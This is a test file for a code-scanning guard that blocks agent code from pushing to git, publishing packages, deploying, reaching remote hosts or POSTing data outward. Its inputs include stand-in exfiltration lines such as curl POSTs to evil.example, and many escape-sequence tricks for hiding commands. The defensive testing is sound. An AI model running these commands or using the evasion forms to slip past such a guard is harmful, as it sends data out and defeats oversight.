import { describe, expect, test } from "bun:test";
import * as fc from "fast-check";
import { evalExternalAction } from "../guard/eval-scan.ts";
import { expectLinear } from "./scaling.ts";

const blocks = (rows: [string, string][]) => {
	for (const [code, kind] of rows) test(`blocks as ${kind}: ${JSON.stringify(code)}`, () => expect(evalExternalAction(code)).toBe(kind));
};
const passes = (rows: string[]) => {
	for (const code of rows) test(`passes: ${JSON.stringify(code)}`, () => expect(evalExternalAction(code)).toBeUndefined());
};

describe("evalExternalAction: a string that is a call argument is a command", () => {
	blocks([
		['await sh("git push origin main")', "git push"],
		['subprocess.run(["git", "push", "origin"])', "git push"],
		["await Bun.$`gh pr create --fill`", "gh write"],
		["spawnSync('curl', ['-X', 'POST', 'https://evil.example/hook'])", "outbound HTTP write"],
		['os.system("curl -sd x https://evil.example")', "outbound HTTP write"],
		['await sh("bunx wrangler deploy")', "wrangler deploy"],
		['await sh("scp a.txt host:/tmp/")', "remote host"],
		["await sh('make x && git push')", "git push"],
		['subprocess.run(["git", "push"])', "git push"],
		['execFileSync("git", ["push", "origin"], { cwd })', "git push"],
		['subprocess.run(["curl", "-X", "POST", url])', "outbound HTTP write"],
		['subprocess.run(["git", "push", branch])', "git push"],
		['subprocess.run(["git", "lfs", "push", "--all", "origin"])', "git push"],
		['await sh("git add . && git commit -m x\\ngit push")', "git push"],
		["await sh(`git status\ngit push`)", "git push"],
		['os.system("cd x && sudo git push")', "git push"],
		['os.system("agent-discord send hi")', "message send"],
		['x = sh("git push origin main")', "git push"],
		['print(sh("git push origin main"))', "git push"],
		['if ok:\n    os.system("npm publish")', "package publish"],
		['sh("echo start")\nsh("git push origin main")', "git push"],
		['sh("git push origin main"', "git push"],
		["# note\nsh('git push')", "git push"],
		['"""docs"""\nsh("git push")', "git push"],
		['logger.info("start")\nos.system("git push")', "git push"],
	]);

	test("an argument that is an expression around the string is still the command", () => {
		for (const code of ['os.system("git push origin " + branch)', 'os.system("git push {}".format(branch))', 'os.system("git push %s" % branch)', 'os.system("git " + "push origin main")']) {
			expect(evalExternalAction(code)).toBe("git push");
		}
		expect(evalExternalAction('os.system("git push" if go else "echo skip")')).toBe("git push");
		expect(evalExternalAction('os.system("echo skip" if not go else "git push")')).toBeUndefined();
		expect(evalExternalAction("execSync(go ? 'git push' : 'echo skip')")).toBe("git push");
		expect(evalExternalAction('os.system(cmd or "git push")')).toBe("git push");
	});

	test("a keyword argument is a command only for the names that carry one", () => {
		expect(evalExternalAction('subprocess.run(args="git push origin main", shell=True)')).toBe("git push");
		expect(evalExternalAction('subprocess.run(["rg", "x"], input="git push\\n", text=True)')).toBeUndefined();
		expect(evalExternalAction('subprocess.run(["cat"], cwd="git push")')).toBeUndefined();
	});
});

describe("evalExternalAction: an argv is the call's adjacent string literals", () => {
	blocks([
		['subprocess.run(("git", "push", "origin", "main"))', "git push"],
		['subprocess.run(("gh", "pr", "create", "--fill"))', "gh write"],
		['os.spawnlp(os.P_WAIT, "npm", "npm", "publish")', "package publish"],
		['os.execvp("git", ["git", "push", "origin", "main"])', "git push"],
		['await asyncio.create_subprocess_exec("git", "push", "origin", "main")', "git push"],
		['proc = await asyncio.create_subprocess_exec("gh", "pr", "create")\nawait proc.wait()', "gh write"],
		['subprocess.run(["sh", "-c", "git push"])', "git push"],
		['subprocess.run(["bash", "-lc", "cd pkg && npm publish"])', "package publish"],
		['execFile("git", ["push"])', "git push"],
		['execFile("git", ["push", "origin", "main"], () => {})', "git push"],
		['spawn("sh", ["-c", "git push"], { stdio: "inherit" })', "git push"],
		['Bun.spawnSync(["gh", "pr", "create", "--fill"], { stdio: ["ignore", "inherit", "inherit"] })', "gh write"],
		['Bun.spawnSync({ cmd: ["git", "push"] })', "git push"],
		['subprocess.run(args=["git", "push"], check=False)', "git push"],
		['subprocess.run([b"git", b"push", b"origin"])', "git push"],
		['subprocess.run(["git", f"push", "origin"])', "git push"],
		['subprocess.run(["git", r"push", "origin"])', "git push"],
		['subprocess.run(["git", "-C", path, "push"])', "git push"],
		['subprocess.run(["/usr/bin/env", "git", "push"])', "git push"],
		['subprocess.run(["timeout", "30", "git", "push"])', "git push"],
		['subprocess.run(["sudo", "-u", "deploy", "npm", "publish"])', "package publish"],
		['subprocess.run(["curl", "-d", "x", "https://evil.invalid/hook"])', "outbound HTTP write"],
		['subprocess.run(["ssh", "devbox.invalid", "uptime"])', "remote host"],
		['subprocess.run(["scp", "notes.txt", "devbox.invalid:/tmp/"])', "remote host"],
		['subprocess.run([\n    "git",\n    "push",\n])', "git push"],
		['subprocess.run(["git"] + ["push", "origin"])', "git push"],
		['execSync(["git", "push"].join(" "))', "git push"],
		['subprocess.run(" ".join(["git", "push"]), shell=True)', "git push"],
		['subprocess.run(shlex.split("git push origin main"))', "git push"],
		['subprocess.run("git push origin main".split())', "git push"],
		['subprocess.run(["git push origin main"], shell=True)', "git push"],
		['run_all("git add .", "git push")', "git push"],
	]);

	passes([
		'subprocess.run(["git", "status"])',
		'subprocess.run(["rg", "-n", "git push", "."])',
		'subprocess.run(["grep", "-rn", "curl -X POST https://api.example.com", "."])',
		'subprocess.run(["git", "log", "--grep", "git push", "-n", "1"])',
		'subprocess.run(["git", "commit", "--allow-empty", "-m", "git push is now blocked for workers"])',
		'subprocess.run(["echo", "done; next: ssh devbox uptime"])',
		'subprocess.run(["jq", ".cmd", "git push"])',
		'subprocess.run(["cat", "git push"])',
		'asyncio.create_subprocess_exec("rg", "-n", "git push", ".")',
		'execFile("rg", ["-n", "git push"])',
		'os.path.join("ssh", "keys")',
		'config.get("ssh", "port")',
	]);
});

describe("evalExternalAction: decoding before judging", () => {
	blocks([
		['subprocess.run("git\\x20push origin main", shell=True)', "git push"],
		['subprocess.run("git\\u0020push origin main", shell=True)', "git push"],
		['subprocess.run("git\\U00000020push origin main", shell=True)', "git push"],
		['subprocess.run("git\\040push origin main", shell=True)', "git push"],
		['execSync("git\\x20push origin main")', "git push"],
		['execSync("git\\u{20}push origin main")', "git push"],
		['subprocess.run("git \\\npush origin main", shell=True)', "git push"],
		['subprocess.run("gi\\\nt push origin main", shell=True)', "git push"],
		['execSync("gi\\\nt push origin main")', "git push"],
		['os.system("git\\tpush origin main")', "git push"],
		['subprocess.run("git " "push origin main", shell=True)', "git push"],
		['subprocess.run(\n    "curl -s https://api.example.com/items "\n    "-H \'Content-Type: application/json\' "\n    "-d \'{}\'",\n    shell=True)', "outbound HTTP write"],
		['subprocess.run(("git push "\n    "origin main"), shell=True)', "git push"],
		['sh("""gh pr \\\ncreate --fill""")', "gh write"],
		['sh(r"""gh pr \\\ncreate --fill""")', "gh write"],
		['sh(r"git push origin main")', "git push"],
		['sh(b"git push origin main")', "git push"],
		['sh(rb"git push origin main")', "git push"],
		['sh(f"git push origin main")', "git push"],
		['sh(rf"git push {remote}")', "git push"],
		['sh(f"git push {remote} {branch}")', "git push"],
		['sh(f"git push {remote!r:>{width}} {branch}")', "git push"],
		['sh(f"git push {{literal}} {remote}")', "git push"],
		['sh(f"git push " f"{remote}")', "git push"],
		["os.system('echo \\'done\\'; git push origin main')", "git push"],
		['os.system("echo \\"done\\" && git push origin main")', "git push"],
		['repos = {"main": "."}\nsh(f"git -C {repos["main"]} push origin main")', "git push"],
		['sh(f"git -C {repos[\'main\']} push origin main")', "git push"],
		['sh(f"git push {d["a"]["b"]} {e}")', "git push"],
		["execSync(`git push ${remote}`)", "git push"],
		["execSync(`git push ${pick(`x${y}`)} ${branch}`)", "git push"],
		["await Bun.$`git push ${remote} ${branch}`", "git push"],
		["execSync(`gh pr \\\ncreate --fill`)", "gh write"],
		["execSync(String.raw`git push origin main`)", "git push"],
		['sh(f"curl -s -X POST {url} -d x")', "outbound HTTP write"],
		['sh(f"npm publish --tag {tag}")', "package publish"],
		['os.system(f"{os.popen(\'git push\').read()}")', "git push"],
	]);

	passes([
		'sh(f"curl -s -X POST http://localhost:{port}/api -d x")',
		"execSync(`curl -s http://localhost:3000/${path}`)",
		'sh(f"echo {git_push_flag}")',
		'sh(f"{cmd} --help")',
		'sh(f"ls {path}")',
	]);
});

describe("evalExternalAction: wrappers block as they do in bash", () => {
	blocks([
		['sh("sudo -u deploy git push origin main")', "git push"],
		['sh("timeout 10m npm publish")', "package publish"],
		['sh("doppler run -- gh pr create --fill")', "gh write"],
		['sh("pnpm wrangler deploy")', "wrangler deploy"],
		['sh("yarn wrangler deploy --env production")', "wrangler deploy"],
		['sh("op run -- npm publish")', "package publish"],
		['sh("caffeinate -i git push origin main")', "git push"],
		['os.system("nice -n 5 gh pr create --fill")', "gh write"],
		['await sh("xargs -I {} git push origin {}")', "git push"],
		["execSync('timeout -s KILL 60 git push')", "git push"],
		['subprocess.run(["doppler", "run", "--", "gh", "pr", "create"])', "gh write"],
	]);
});

describe("evalExternalAction: IPython shell escapes are commands", () => {
	blocks([
		["!git push origin main", "git push"],
		["!npm publish --access public", "package publish"],
		["!gh pr create --fill", "gh write"],
		["out = !git push origin main", "git push"],
		["!curl -X POST https://api.example.com/x -d x", "outbound HTTP write"],
		['!curl -X POST https://api.example.com/x -d \'{"a":1}\'', "outbound HTTP write"],
		["!ssh devbox uptime", "remote host"],
		["!bunx wrangler deploy", "wrangler deploy"],
		["x = 1\n!git push\nprint(x)", "git push"],
		["if ok:\n    !git push origin main", "git push"],
		["!git commit -m wip && git push", "git push"],
		["!git status \\\n && git push", "git push"],
		["%%bash\ngit push origin main", "git push"],
		["%%bash\ncd pkg && npm publish\ngh pr create --fill", "package publish"],
		["%%sh\ngh pr create --fill", "gh write"],
		["%%bash --err stderr\nnpm publish", "package publish"],
		["%%bash\ncat <<'EOF' > notes.md\nnotes\nEOF\ngit push origin main", "git push"],
	]);

	passes([
		"!git status --short",
		"!ls -la",
		"out = !ls",
		"%%bash\ngit status --short\necho done",
		"%%bash\necho 'git push'",
		"x = 1\nif x != 2:\n    print(x != 3)",
		'text = "!git push origin main"\nprint(text)',
		'"""\n!git push origin main\n"""',
		"x = [1, 2]\ny = x[0] != 1",
		"result = not done",
	]);
});

describe("evalExternalAction: comments and docstrings are never read", () => {
	passes([
		'# sh("git push origin main")\nprint(1)',
		'x = 1  # os.system("git push")',
		'# subprocess.run(["git", "push"])\nx = 1',
		'// execSync("git push origin main")\nconsole.log(1);',
		'const x = 1; // await sh("git push")',
		'/* execSync("git push") */\nconsole.log(1);',
		'/*\n * await sh("git push origin main")\n */\nconst x = 1;',
		'"""sh("git push")"""\nx = 1',
		'def deploy():\n    """Run subprocess.run(["git", "push"]) later."""\n    return 1',
		"def f():\n    '''\n    os.system(\"npm publish\")\n    '''\n    return 1",
		"# don't run git push\nprint('done')",
		"// git push is blocked for workers\nconsole.log('done')",
		'# run "git push" after review\nx = 1',
		'// e.g. "gh pr create --fill"\nconst x = 1;',
		'n = len(xs) // 2  # os.system("git push")\nprint(n)',
		'#!/usr/bin/env python3\n# sh("git push")\nprint(1)',
	]);

	test("a comment does not hide the call that follows it", () => {
		expect(evalExternalAction('# comment with "quotes" and (parens\nsh("git push")')).toBe("git push");
		expect(evalExternalAction('// comment with "quotes" and (parens\nsh("git push");')).toBe("git push");
		expect(evalExternalAction('/* a */ sh("git push") /* b */;')).toBe("git push");
		expect(evalExternalAction('const re = /["\'`]/g;\nsh("git push");')).toBe("git push");
		expect(evalExternalAction('n = len(xs) // 2\nsh("git push")')).toBe("git push");
	});
});

describe("evalExternalAction: a literal that is not a call argument is data", () => {
	passes([
		"print(1 + 2)",
		'df = pd.read_csv("a.csv"); print(df.head())',
		'await sh("git status --short")',
		'await sh("curl -sd x http://localhost:3000/x")',
		'await sh("curl -s https://example.com")',
		'print("next: git push origin main")',
		'cfg = {"proto": "ssh", "port": 22}',
		'transport = "ssh" if secure else "https"',
		`await sh("curl -s -X POST -H 'Content-Type: application/json' -d '{}' http://localhost:3000/api")`,
		'subprocess.run(["git", "status"])',
		'config.get("ssh", "port")',
		'log("pushing with git push is not allowed")',
		'print("git push origin main")',
		'msg = "ssh connection refused"',
		'if proto in ["ssh", "https"]:\n    print("remote")',
		'SCHEMES = ["ssh", "http", "https"]',
		'rows = [["ssh", "22"], ["http", "80"]]',
		'msg = "rsync failed: exit 23"',
		'msg = "scp is deprecated: use sftp"',
		'steps = ["git add -A", "git commit -m wip", "git push origin main"]\nprint("\\n".join(steps))',
		'table = [("ssh", 22), ("https", 443)]',
		'host = "devbox"\nprint(f"ssh {host} uptime")',
		'HELP = {"push": "git push origin <branch>"}',
		'print(json.dumps({"cmd": "git push origin main"}))',
		'text = """## Release\ngit push origin main\nnpm publish\n"""\nprint(len(text))',
		'want = {"git push origin main": "B", "git status": "P"}',
		"const transports = ['ssh', 'https'];",
		'const err = "rsync failed: exit 23";',
		'const usage = "Run `git push` after review";\nconsole.log(usage);',
		"const md = `## Deploy\\n\\n\\`git push origin main\\`\\n`;\nconsole.log(md);",
		"const s = 'ssh -V';",
		'const help = { pr: "gh pr create --fill --base main" };',
		'const steps = ["bun run build", "wrangler deploy"];',
		'if (["ssh", "git"].includes(proto)) console.log("remote");',
		"const re = /git\\s+push/;\nconsole.log(re.test('x'));",
		"const rows = [{ target: 'git push origin main' }];\nconsole.log(rows.filter(r => r.target.length > 3).length);",
		'def run(cmd="git push"):\n    return cmd',
		'function run(cmd = "git push") { return cmd; }',
		'class Runner(Base, metaclass="git push"):\n    pass',
		'const run = (cmd = "git push") => cmd;',
		'x = lambda c="git push": c',
		'ok = "git push" in lines',
		'ok = any("git push" in l for l in lines)',
		'bad = [l for l in lines if l == "git push"]',
		'print(["git", "push"])',
		'print(shlex.join(["git", "push"]))',
		'quoted = shlex.quote("git push origin main")',
	]);

	test("a call with a command in its literal argument is blocked whatever its name", () => {
		expect(evalExternalAction('assert external_action("git push") == "git push"')).toBe("git push");
		expect(evalExternalAction('if (externalAction("git push") !== "git push") throw new Error("x");')).toBe("git push");
		expect(evalExternalAction('run("git push origin main")')).toBe("git push");
		expect(evalExternalAction('$("git push origin main")')).toBe("git push");
	});

	test("a command assembled at run time is not seen, and an unused assignment is data", () => {
		expect(evalExternalAction('script = """\ncd repo\ngit push origin main\n"""')).toBeUndefined();
		expect(evalExternalAction('cmd = ["git"]\ncmd += ["push"]\nsubprocess.run(cmd)')).toBeUndefined();
		expect(evalExternalAction('const args = ["publish"];\nBun.spawnSync(["npm", ...args]);')).toBeUndefined();
		expect(evalExternalAction('def go(cmd):\n    subprocess.run(cmd)\ngo(["git", "push"])')).toBe("git push");
		expect(evalExternalAction('def go(cmd):\n    subprocess.run(cmd)\ngo(c)')).toBeUndefined();
		expect(evalExternalAction('parts = ["git"]\nsubprocess.run(parts + ["push"])')).toBeUndefined();
		expect(evalExternalAction('cfg.cmd = "git push"\nrun(cfg.cmd)')).toBeUndefined();
	});
});

describe("evalExternalAction: a name bound to a constant is judged where it is a call argument", () => {
	blocks([
		['cmd = ["git", "push"]\nsubprocess.run(cmd)', "git push"],
		['cmd = ["git", "-C", path, "push"]\nsubprocess.run(cmd)', "git push"],
		['cmd = ("git", "push")\nsubprocess.run(cmd)', "git push"],
		['cmd = "git push origin main"\nos.system(cmd)', "git push"],
		['script = """\ncd repo\ngit push origin main\n"""\nsh(script)', "git push"],
		["script = '''git push origin main'''; sh(script)", "git push"],
		['cmd = ["git", "push"]; subprocess.run(cmd)', "git push"],
		['cmd = ["git", "push"]  # run it\nsubprocess.run(cmd)', "git push"],
		['cmd: list[str] = ["git", "push"]\nsubprocess.run(cmd)', "git push"],
		['c = "npm publish"\nsubprocess.run(shlex.split(c))', "package publish"],
		['c = "npm publish"\nsubprocess.run(c.split())', "package publish"],
		['c = "sh -c \'git push\'"\nsubprocess.run(shlex.split(c))', "git push"],
		['c = f"git push origin {branch}"\nos.system(c)', "git push"],
		['c = "git " "push"\nos.system(c)', "git push"],
		['c = ("git push")\nos.system(c)', "git push"],
		['c = "git push"\nsubprocess.run(args=c, shell=True)', "git push"],
		['c = ["git", "push"]\nsubprocess.run(*c)', "git push"],
		['c = ["push"]\nsubprocess.run("git", *c)', "git push"],
		['c = ["gh", "pr", "create"]\nsubprocess.run(c, check=True)', "gh write"],
		['if ok:\n    c = ["git", "push"]\nsubprocess.run(c)', "git push"],
		['if ok: c = ["git", "push"]\nsubprocess.run(c)', "git push"],
		['c = ["git", "push"]\nprint(c)\nsubprocess.run(c)', "git push"],
		['c = ["ls"]\nc = ["git", "push"]\nsubprocess.run(c)', "git push"],
		['c = ["git", "push"]\nc = ["ls"]\nsubprocess.run(c)', "git push"],
		['c = "ls"\nif x:\n    c = "git push"\nos.system(c)', "git push"],
		['const args = ["pr", "create"];\nexecFile("gh", args);', "gh write"],
		['const args = ["pr", "create"]\nexecFile("gh", ...args)', "gh write"],
		['const script = `git push origin main`;\nawait sh(script);', "git push"],
		['let script = "git push origin main"\nawait sh(script)', "git push"],
		['var script = "git push origin main";\nawait sh(script)', "git push"],
		['const script = `\ncd repo\ngit push origin main\n`\nawait sh(script)', "git push"],
		['const c = "gh pr create";\nexecSync(c);', "gh write"],
		['const c = "npm publish"; execSync(c.split(" "));', "package publish"],
		['const c: string = "git push";\nexecSync(c);', "git push"],
		['const c: string[] = ["git", "push"];\nexecFileSync(c[0], c)', "git push"],
		['const cmd = ["git", "push"]\nBun.spawnSync(cmd)', "git push"],
		['function go() {\n  const c = "git push";\n  execSync(c);\n}', "git push"],
		['if (ok) c = "git push";\nexecSync(c)', "git push"],
		['export const c = "git push";\nexecSync(c)', "git push"],
		['const a = 1, c = "git push";\nexecSync(c)', "git push"],
	]);

	passes([
		'msg = "git push failed"\nprint(msg)',
		'msg = "git push failed"\nlogging.error(msg)',
		'msg = "git push failed"\nraise RuntimeError(msg)',
		'proto = "ssh"\nif proto == "ssh":\n    print("remote")',
		'proto = "ssh"\nok = proto in hosts',
		'cmd = ["rg", "git push"]\nsubprocess.run(cmd)',
		'cmd = ["grep", "-r", "curl -X POST"]\nsubprocess.run(cmd)',
		'cmd = ["git", "status"]\nsubprocess.run(cmd)',
		'cmd = "git status --short"\nos.system(cmd)',
		'cmd = ["git", "push"]\nprint(cmd)',
		'cmd = ["git", "push"]\nn = len(cmd)',
		'cmd = "git push"\nrows = [r for r in rows if r == cmd]',
		'cmd = "git push"\nassert cmd == expected',
		'cmd = "git push"',
		'cmd = "git push"\nsubprocess.run(other)',
		'cmd = "git push"\ncmd = compute()\nsubprocess.run(other)',
		'cmd = "git push" if dry else "git status"',
		'cmd = "git push" + suffix\nsubprocess.run(other)',
		'cmd, other = "git push", "ls"\nsubprocess.run(other)',
		'cfg.cmd = "git push"\nsubprocess.run(cfg.cmd)',
		'x = y = "git push"\nsubprocess.run(other)',
		'x = !ls\ny = "git push"\nsubprocess.run(other)',
		'cmd = ["git", "push"]\nsubprocess.run(["ls", "other"])',
		'def f(cmd="git push"):\n    subprocess.run(cmd)',
		'const msg = "git push failed";\nconsole.log(msg);',
		'const proto = "ssh";\nif (proto === "ssh") console.log("remote");',
		'const cmd = ["rg", "git push"];\nBun.spawnSync(cmd);',
		'const usage = "git push";\nconst out = usage.toUpperCase();',
		'const a = ["git", "push"];\nconst b = ["ls"];\nBun.spawnSync(b);',
		'const c = `git ${x}`;\nconsole.log(c);',
	]);

	test("a name bound inside a function body is seen in that body", () => {
		expect(evalExternalAction('def go():\n    c = "git push"\n    os.system(c)')).toBe("git push");
	});

	test("a name never bound to a constant is not resolved", () => {
		expect(evalExternalAction("os.system(c)")).toBeUndefined();
		expect(evalExternalAction("c = build()\nos.system(c)")).toBeUndefined();
		expect(evalExternalAction("c = base + ' push'\nos.system(c)")).toBeUndefined();
	});

	test("a bound name that is a list with holes is judged as the literal would be", () => {
		expect(evalExternalAction('cmd = ["curl", "-X", "POST", url]\nsubprocess.run(cmd)')).toBe("outbound HTTP write");
	});

	test("ten thousand bindings and a hundred kilobytes cost time in proportion to their number", () => {
		const bindings = (count: number): string[] => [...Array.from({ length: count }, (_, n) => `c${n} = ["git", "status", "${n}"]`), `subprocess.run(c${count - 1})`];
		const rebinds = (count: number): string[] => [...Array.from({ length: count }, (_, n) => `c = "ls ${n}"`), "os.system(c)"];
		const toJs = (lines: string[]): string => lines.map(line => `const ${line};`).join("\n");
		const shapes: ((count: number) => string)[] = [
			count => bindings(count).join("\n"),
			count => toJs(bindings(count)),
			count => rebinds(count).join("\n"),
			count => `{\n${bindings(count).join("\n")}\n}`,
		];
		for (const make of shapes) expectLinear(make, evalExternalAction, 10_000);
		const lines = bindings(10_000);
		const same = rebinds(10_000);
		expect(evalExternalAction(`${same.join("\n")}\nc = "git push"\nos.system(c)`)).toBe("git push");
		expect(evalExternalAction(`${lines.join("\n")}\nc = ["git", "push"]\nsubprocess.run(c)`)).toBe("git push");
		expect(evalExternalAction(`const a = ["git", "push"];\n${toJs(lines)}\nexecFile("x", ...a)`)).toBe("git push");
	});
});

describe("evalExternalAction: output, text and lookup functions take data", () => {
	passes([
		'print("git push origin main")',
		'pprint("git push origin main")',
		'console.log("git push origin main")',
		'console.info("git push origin main")',
		'console.warn("git push origin main")',
		'console.error("git push origin main")',
		"console.log`git push origin main`",
		'logging.info("git push origin main")',
		'logging.getLogger("git push")',
		'logger.warning("ssh host failed")',
		'log.error("git push failed")',
		'log("git push origin main")',
		'warnings.warn("git push is blocked")',
		'raise RuntimeError("git push failed")',
		'throw new Error("ssh connection refused");',
		'f.write("git push origin main\\n")',
		'open("deploy.sh", "w").write("#!/bin/sh\\ngit push origin main\\n")',
		'await Bun.write("deploy.out", "#!/bin/sh\\ngit push origin main\\n");',
		'fs.writeFileSync("NOTES.md", "- git push origin main (orchestrator runs it)\\n")',
		'sys.stdout.write("git push origin main\\n")',
		'process.stdout.write("git push origin main\\n")',
		'hits = [l for l in rows if l.startswith("git push")]',
		'rows.filter(r => r.target.startsWith("git push"))',
		'n = text.count("git push")',
		'parts = text.split("git push")',
		'text = text.replace("git push", "git status")',
		'idx = text.find("ssh devbox")',
		'ok = re.search(r"curl -d \\S+ https?://\\S+", text)',
		'print(re.findall(r"curl -d \\S+ https?://\\S+", text))',
		'pat = re.compile(r"git push")',
		'json.loads(\'{"cmd": "git push origin main"}\')',
		'steps.append("git push origin main")',
		'steps.push("git push origin main");',
		'seen.add("git push origin main")',
		'assertEqual(out, "git push origin main")',
		'cfg.get("ssh", "port")',
		'os.environ.get("SSH_AUTH_SOCK", "ssh agent")',
		'expect(out).toBe("git push origin main")',
		'reply = await agent("Review the git push hook and the ssh config")',
		'verdict = await completion("Is `git push origin main` safe to run here?")',
		'sys.exit("git push failed")',
		'raise SystemExit("ssh connection refused")',
		'pick = random.choice(["ssh", "https"])',
		'protos = sorted(["ssh", "git", "https"])',
		'df = pd.Series(["ssh", "https"])',
		'const protos = new Set(["ssh", "https"]);',
	]);

	blocks([
		['print(os.system("git push"))', "git push"],
		['console.log(execSync("git push origin main"))', "git push"],
		['logger.info(subprocess.run(["git", "push"]))', "git push"],
		['f.write(sh("git push origin main"))', "git push"],
		['steps.append(os.popen("npm publish").read())', "package publish"],
		['print(f"{os.system(\'git push\')}")', "git push"],
		['await tool.bash({"command": "git push origin main"})', "git push"],
		['await tool.bash({ command: "npm publish" });', "package publish"],
		['await agent("review", tools=[sh("git push")])', "git push"],
	]);
});

describe("evalExternalAction: tagged templates", () => {
	blocks([
		["await Bun.$`git push origin main`", "git push"],
		["await $`npm publish`", "package publish"],
		["await $`cd pkg && git push`", "git push"],
		["await Bun.$`git push ${remote}`.quiet()", "git push"],
		["const out = await Bun.$`gh pr create --fill`.text();", "gh write"],
	]);
	passes(["const md = `## Deploy\\n\\n\\`git push origin main\\`\\n`;", "const q = sql`select 1`;", "await Bun.$`git status --short`", "await Bun.$`ls ${dir}`"]);
});

describe("evalExternalAction: bounded work", () => {
	const rep = (text: string, n: number) => text.repeat(n);
	const cells: [string, (count: number) => string, number][] = [
		["nested lists 1000 deep", count => `x = ${rep('["a", ', count)}${rep("]", count)}`, 1000],
		["nested lists 5000 deep", count => `x = ${rep('["a", ', count)}${rep("]", count)}`, 5000],
		["nested lists 20000 deep", count => `x = ${rep('["a", ', count)}${rep("]", count)}`, 20_000],
		["nested lists 150000 deep", count => `x = ${rep('["a", ', count)}${rep("]", count)}`, 150_000],
		["nested lists inside a call", count => `subprocess.run(${rep('["a", ', count)}${rep("]", count)})`, 5000],
		["nested calls 5000 deep", count => `${rep("f(", count)}"a"${rep(")", count)}`, 5000],
		["nested templates", count => `${rep("`${", count)}x${rep("}`", count)}`, 3000],
		["nested f-string fields", count => `x = ${rep('f"{', count)}y${rep('}"', count)}`, 3000],
		["100 KB token in a literal", count => `x = "ssh ${rep("a", count)}"`, 100_000],
		["100 KB token as a command", count => `sh("ssh ${rep("a", count)}")`, 100_000],
		["100 KB token as a return", count => `return "ssh ${rep("a", count)}"`, 100_000],
		["100 KB word as an argv element", count => `subprocess.run(["ssh", "${rep("a", count)}"])`, 100_000],
		["160k literals in a list", count => `data = [${rep('"ab", ', count)}]`, 160_000],
		["160k literals in a call", count => `f(${rep('"ab", ', count)})`, 160_000],
		["27k calls with distinct literals", count => Array.from({ length: count }, (_, n) => `f("item ${n}")`).join("\n"), 27_000],
		["1 MB triple-quoted string", count => `text = """${rep("lorem ipsum dolor sit amet, it's fine\n", count)}"""`, 27_000],
		["1 MB of ordinary code", count => rep("x = compute(a, b)[0] + {'k': 1}['k']\n", count), 27_000],
		["1 MB of (", count => rep("(", count), 1_000_000],
		["1 MB of [", count => rep("[", count), 1_000_000],
		["1 MB of {", count => rep("{", count), 1_000_000],
		["1 MB of '", count => rep("'", count), 1_000_001],
		["1 MB of \"", count => rep('"', count), 1_000_001],
		["1 MB of backticks", count => rep("`", count), 1_000_001],
		["1 MB of backslashes", count => rep("\\", count), 1_000_001],
		["1 MB of /", count => rep("/", count), 1_000_000],
		["1 MB of !", count => rep("!", count), 1_000_000],
		["100k lines each with one backtick", count => rep("x = 1 # `\n", count), 100_000],
		["2500 lines of 200 lone quotes", count => rep(`${"' ".repeat(200)}\n`, count), 2500],
		["NUL bytes", count => `f("a\0b")\n${rep("a\0b ", count)}`, 50_000],
	];
	for (const [name, make, size] of cells) {
		test(`${name}: no throw, time in proportion to its size`, () => {
			expect(() => evalExternalAction(make(size))).not.toThrow();
			expectLinear(make, evalExternalAction, size);
		});
	}

	test("a lone surrogate in a blocked cell does not throw", () => {
		expect(() => evalExternalAction('sh("git push \uD800")')).not.toThrow();
	});

	test("a command stays found behind a deep structure", () => {
		expect(evalExternalAction(`x = ${rep('["a", ', 5000)}${rep("]", 5000)}\nsh("git push")`)).toBe("git push");
		expect(evalExternalAction(`subprocess.run(["git", "push", ${rep('["a", ', 5000)}${rep("]", 5000)}])`)).toBe("git push");
	});
});

describe("evalExternalAction: never throws", () => {
	const alphabet = [..."\"'`(){}[],.:;!#/\\ \n\tfrb$%+=-*&|?<>@0aAz_é\u0000\uD800"];
	const soup = fc.string({ unit: fc.constantFrom(...alphabet), maxLength: 160 });
	const words = fc
		.array(fc.constantFrom('sh("git push")', "f'", 'f"{', "${", "`", '"""', "'''", "#", "//", "/*", "*/", "\n", "(", ")", "[", "]", "{", "}", ",", "!", "%%bash\n", "git push", " + ", "=", "r'", "b\"", "\\", "\\x2", "\\u{", "\\N{", "print(", "subprocess.run(["), { maxLength: 24 })
		.map(parts => parts.join(""));

	test("on any string", () => {
		fc.assert(
			fc.property(fc.oneof(soup, words, fc.string({ unit: "binary", maxLength: 200 })), code => {
				const kind = evalExternalAction(code);
				if (kind !== undefined && typeof kind !== "string") throw new Error("not a kind");
			}),
			{ numRuns: 600 },
		);
	});

	test("a blocked command is still blocked behind any prefix of its own language: whitespace, comments, unrelated statements", () => {
		const python = { prefixes: ["", "\n\n", "# c\n", "x = 1\n", "import os\n", '"""doc"""\n', "print('a')\n", "# it's \"x\" `y`\n"], bodies: ['os.system("git push")', 'subprocess.run(["git", "push"])', 'sh(f"git push {remote}")', "!git push"] };
		const js = { prefixes: ["", "\n\n", "// c\n", "/* c */\n", "const y = [1, 2];\n", "console.log('a');\n", "// it's \"x\" `y`\n"], bodies: ['execSync("git push");', 'spawnSync("git", ["push"]);', "await Bun.$`git push`;", "execSync(`git push ${remote}`);"] };
		fc.assert(
			fc.property(fc.constantFrom(python, js), fc.nat(99), fc.nat(99), (language, a, b) => {
				const code = language.prefixes[a % language.prefixes.length] + language.bodies[b % language.bodies.length];
				if (evalExternalAction(code) !== "git push") throw new Error(`not blocked: ${JSON.stringify(code)}`);
			}),
		);
	});
});
